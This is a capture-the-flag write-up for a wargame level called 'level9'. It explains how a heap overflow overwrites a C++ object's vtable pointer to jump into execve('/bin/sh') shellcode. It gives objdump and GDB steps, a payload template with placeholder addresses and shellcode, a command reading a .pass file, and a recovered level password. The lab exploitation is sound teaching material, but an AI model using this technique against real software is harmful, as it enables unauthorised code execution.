# Intro

This guide describes the process used to exploit a C++ virtual pointer (vptr) overwrite vulnerability in the level9 executable. The vulnerability is caused by an unbounded memory copy into a heap-allocated C++ object, allowing an attacker to overflow into adjacent heap chunks.

The objective is to overflow the first object, overwrite the vptr of an adjacent second object, and redirect execution to a shellcode payload when the program attempts to call a virtual method.

# Exploit

The level9 binary contains a heap-based buffer overflow flaw involving C++ objects. When C++ objects with virtual methods are allocated on the heap, the compiler automatically inserts a hidden Virtual Table Pointer (vptr) at the very beginning of the object in memory.

The exploit abuses a buffer overflow to:

* Fill the first object's buffer.
* Overflow into the adjacent second object.
* Overwrite the second object's vptr with an attacker-controlled heap address.
* Forge a fake Virtual Table (vtable) inside the first object.
* Redirect execution flow to shellcode when the virtual method is called.

---

## Type of Exploit

C++ Virtual Table (vptr) Hijacking via Heap Overflow

In C++, virtual functions are resolved dynamically at runtime using a vtable.

Every object of a polymorphic class contains a vptr (usually located in the first 4 bytes of the object) that points to an array of function pointers (the vtable). When a virtual function is called, the program reads the vptr, looks up the correct function pointer in the vtable, and jumps to it.

By overwriting the vptr of an object, an attacker can trick the program into using a fake vtable. When the program attempts to call a legitimate virtual function, it instead dereferences the fake vtable and executes the attacker's payload.

---

# Step by step

Step 0 – Execute the Binary

Start the binary normally to understand its expected input:

```bash
./level9 AAAA
```

---

## Step 1 – Finding Allocation size in disassembly

Before exploiting, we need to determine how large the vulnerable heap objects are. We can do this by examining the disassembly:

```bash
objdump -d level9
```

Look at the main function for calls to the C++ memory allocator, operator new. In disassembly, this appears as a call to _Znwj.

```bash
movl   $0x6c, (%esp)
call   0x80484b0 <_Znwj@plt>
```

### Result
The instruction `movl $0x6c, (%esp)` pushes the allocation size onto the stack before calling new.
The object size is: `0x6c = 108 bytes`.

---

## Step 2 – Calculating Padding Size

C++ objects on 32-bit systems begin with the hidden virtual pointer:

```text
[ vptr (4 bytes) ][ object fields / data buffer ]
```

Because the total object size is 108 bytes, the space available for data after the vptr is:
```text
108 - 4 = 104 bytes.
```

### Result
To cleanly overflow Object A and reach the exact start of Object B (where Object B's vptr lives), we need exactly 104 bytes of padding.
Padding payload: `"A" * 104`

---

## Step 3 – Locating Virtual Call via Disassembly

We need to confirm exactly how the program dispatches the virtual function, so we know how it will use our overwritten pointer.

```bash
objdump -d level9
```

Look for the standard indirect call sequence used for C++ virtual dispatch:

```bash
mov    (%eax), %edx     ; Load the object's vtable pointer (vptr) into EDX
mov    (%edx), %edx     ; Dereference the vtable to get the first function pointer
call   *%edx            ; Jump to the function
```

### Result
This sequence confirms the exploit path. If we overwrite Object B's vptr with a heap address we control, `%edx` will load our fake function pointer, and `call *%edx`¸ will execute our payload.

---

## Step 4 – Locating Heap Address (Dynamic Analysis)

While objdump shows us the logic, we must use GDB to find the exact memory address where our payload lands on the heap.

```bash
gdb -q ./level9
(gdb) break *main
(gdb) run AAAA
```

Step through the allocations using nexti until the new operator returns.
Inspect the `EAX register` (which holds the return value of allocations):

```bash
(gdb) info registers
```

Inspect the memory around this address:
```bash
x/32wx [HEAP_ADDRESS]
```

### Result
The user-controlled data starts at [TARGET_HEAP_ADDRESS]. This becomes our target execution address.

---

## Step 5 – Payload Construction

The exploit payload is constructed as follows:

```text
[ Fake Function Pointer ] + [ 104 bytes Padding ] + [ Overwritten vptr ] + [ Shellcode ]
```

1. Fake Function Pointer ([TARGET_HEAP_ADDRESS])
Placed at the very beginning of the buffer. This acts as our fake vtable.

2. Padding ("A" * 104)
Fills the remainder of Object A so we perfectly align with Object B.

3. Overwritten vptr ([TARGET_HEAP_ADDRESS])
This overwrites Object B's vptr, tricking the program into believing the vtable is located at the start of our payload.

4. Shellcode
Standard x86 Linux `execve("/bin/sh")` shellcode.

Assambled paylode is:

```bash
./level9 $(python -c 'print("[TARGET_HEAP_ADDRESS]" + "A"*104 + "[TARGET_HEAP_ADDRESS]" + "[SHELLCODE]")')
```

---

## Step 6 - Run the Payload

```bash
./level9 $(python -c 'print("[TARGET_HEAP_ADDRESS]" + "A"*104 + "[TARGET_HEAP_ADDRESS]" + "[SHELLCODE]")')
```

---

## Step 7 – Retrieve the Password

After successful execution, the password may be retrieved as instructed in the subject.

Example:

```bash
cat /home/user/level9/.pass
```

The password should then be recorded for use in the next level.

---

# Final Exploit Walkthrough

```bash
./level9 $(python -c 'print("[TARGET_HEAP_ADDRESS]" + "A"*104 + "[TARGET_HEAP_ADDRESS]" + "[SHELLCODE]")')
```
---

Summary Cheat Sheet

Payload Field   | Value                   | Source / Discovery Method
----------------|-------------------------|-----------------------------------------
Object Size     | 108 bytes               | Found via objdump -d
Padding         | 104 bytes               | Object Size (108) minus vptr size (4)
Heap Address    | [TARGET_HEAP_ADDRESS]   | Found dynamically via GDB heap inspection
Target Overwrite| Object B's vptr         | Offset 108 bytes from start
Shellcode       | [SHELLCODE]             | Standard x86 execve shellcode

---

# Why This Works

The hijack: The program calls the virtual function on Object B. It looks at Object B's overwritten vptr and goes to [TARGET_HEAP_ADDRESS].

The fake vtable: At [TARGET_HEAP_ADDRESS], the program expects to find a function pointer. It reads the first 4 bytes and treats that as the address to jump to.

The jump: The program jumps to [TARGET_HEAP_ADDRESS] and begins executing instructions, eventually sliding into the shellcode.
---

# Pass

```text
f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728
```